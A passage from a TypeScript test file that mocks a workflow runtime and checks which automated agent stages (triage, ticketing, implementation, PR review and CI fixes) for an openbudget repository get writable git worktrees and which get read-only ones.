          [Symbol.iterator]: function* () {
            return undefined;
          },
        }),
        invoke: () => ({}),
        within: (_pool: string, _opts: unknown, effect: unknown) => effect,
        title: () => ({
          [Symbol.iterator]: function* () {
            return undefined;
          },
        }),
        tags: () => ({
          [Symbol.iterator]: function* () {
            return undefined;
          },
        }),
        subject: () => ({
          [Symbol.iterator]: function* () {
            return undefined;
          },
        }),
        stop: (reason: string) => ({
          [Symbol.iterator]: function* () {
            return { stopped: reason };
          },
        }),
        skip: (reason: string) => ({
          [Symbol.iterator]: function* () {
            return { skipped: reason };
          },
        }),
        start: () => ({
          [Symbol.iterator]: function* () {
            return { runId: "r-child" };
          },
        }),
        runs: () => ({
          [Symbol.iterator]: function* () {
            return [];
          },
        }),
        cancel: () => ({}),
        signal: () => ({}),
        signalAll: () => ({}),
        store: {
          entry: () => ({
            get: {
              [Symbol.iterator]: function* () {
                return { _tag: "None" };
              },
            },
            set: () => ({
              [Symbol.iterator]: function* () {
                return undefined;
              },
            }),
          }),
          entries: () => ({}),
          transaction: (e: unknown) => e,
        },
        every: (interval: string) => ({ kind: "every", interval }),
        daily: (time: string) => ({ kind: "daily", time }),
        webhook: (name: string) => ({ kind: "webhook", name }),
        issues: {},
        pullRequests: {
          wait: () => {
            waitChecksRound++;
            // Round 1: CI failing -> triggers fresh fix-ci-1 worktree.
            // Round 2: CI passing -> review-2 requests changes -> fix-review-2 reuses activeThread!
            // Round 3: CI passing -> review-3 passes -> merges!
            const checks = waitChecksRound === 1 ? "failing" : "passing";
            return {
              [Symbol.iterator]: function* () {
                return {
                  _tag: "Some",
                  value: {
                    state: "open",
                    checks,
                    mergeability: "mergeable",
                    url: "https://github.com/soodoh/openbudget/pull/500",
                  },
                };
              },
            };
          },
          comment: () => ({
            [Symbol.iterator]: function* () {
              return undefined;
            },
          }),
          act: () => ({
            [Symbol.iterator]: function* () {
              return undefined;
            },
          }),
        },
      };

      await import(`./workflows/agent-workflows.ts?stage_wiring=${Date.now()}`);

      // Read-only triage: NO worktree provisioning step, plain { type: "worktree" }.
      currentIssueLabels = ["needs-triage"];
      stageSteps.length = 0;
      stageAgents.length = 0;
      runSyncGen(
        workflowsByName.get("triage")!.body(
          { repo: "soodoh/openbudget", issueNumber: 455 },
          { id: "run-triage" },
        ),
      );
      assert.equal(stageSteps.some((s) => s.endsWith("-worktree")), false);
      assert.deepEqual(stageAgents[0]?.workspace, {
        type: "worktree",
        baseRef: "origin/main",
        startFromOrigin: true,
      });

      // Read-only to-tickets: NO worktree provisioning step, plain { type: "worktree" }.
      currentIssueLabels = ["ready-for-agent", "spec"];
      stageSteps.length = 0;
      stageAgents.length = 0;
      runSyncGen(
        workflowsByName.get("to-tickets")!.body(
          { repo: "soodoh/openbudget", issueNumber: 455 },
          { id: "run-tickets" },
        ),
      );
      assert.equal(stageSteps.some((s) => s.endsWith("-worktree")), false);
      assert.deepEqual(stageAgents[0]?.workspace, {
        type: "worktree",
        baseRef: "origin/main",
        startFromOrigin: true,
      });

      // Writable implement: runs implement-agent-worktree step and binds existing_worktree.
      currentIssueLabels = ["ready-for-agent"];
      stageSteps.length = 0;
      stageAgents.length = 0;
      runSyncGen(
        workflowsByName.get("implement")!.body(
          { repo: "soodoh/openbudget", issueNumber: 455 },
          { id: "run-impl" },
        ),
      );
      assert.equal(stageSteps.includes("implement-agent-worktree"), true);
      assert.deepEqual(stageAgents[0]?.workspace, {
        type: "existing_worktree",
        worktreePath: "/tmp/t3/worktrees/openbudget/implement-agent-worktree",
        branch: "t3/implement-agent-worktree",
      });

      // PR lifecycle without implementThreadId:
      // - fix-ci-1 (round 1): provisions writable fix-ci-1-worktree + existing_worktree
      // - review-2 (round 2): read-only plain { type: "worktree" }, NO review-2-worktree step!
      // - fix-review-2 (round 2): reuses activeThread from fix-ci-1, NO second worktree provisioned!
      // - review-3 (round 3): read-only plain { type: "worktree" }, NO review-3-worktree step!
      stageSteps.length = 0;
      stageAgents.length = 0;
      runSyncGen(
        workflowsByName.get("pr-lifecycle")!.body(
          { repo: "soodoh/openbudget", prNumber: 500 },
          { id: "run-pr" },
        ),
      );
      const provisionedSteps = stageSteps.filter((s) => s.endsWith("-worktree"));
      assert.deepEqual(provisionedSteps, ["fix-ci-1-worktree"]);

      const fixCiLaunch = stageAgents.find((a) => a.name === "fix-ci-1")!;
      assert.deepEqual(fixCiLaunch.workspace, {
        type: "existing_worktree",
        worktreePath: "/tmp/t3/worktrees/openbudget/fix-ci-1-worktree",
        branch: "t3/fix-ci-1-worktree",
      });

      const reviewLaunches = stageAgents.filter((a) => a.name.startsWith("review-"));
      assert.equal(reviewLaunches.length, 2);
      for (const rev of reviewLaunches) {
        assert.deepEqual(rev.workspace, {
          type: "worktree",
          baseRef: "origin/main",
          startFromOrigin: true,
        });
      }

      const fixReviewLaunch = stageAgents.find((a) => a.name === "fix-review-2")!;
      assert.equal(fixReviewLaunch.workspace, undefined);
      assert.deepEqual(fixReviewLaunch.thread, { threadId: "thread-fix-ci-1" });
    } finally {
      Object.assign(g, previous);
    }
  });
});
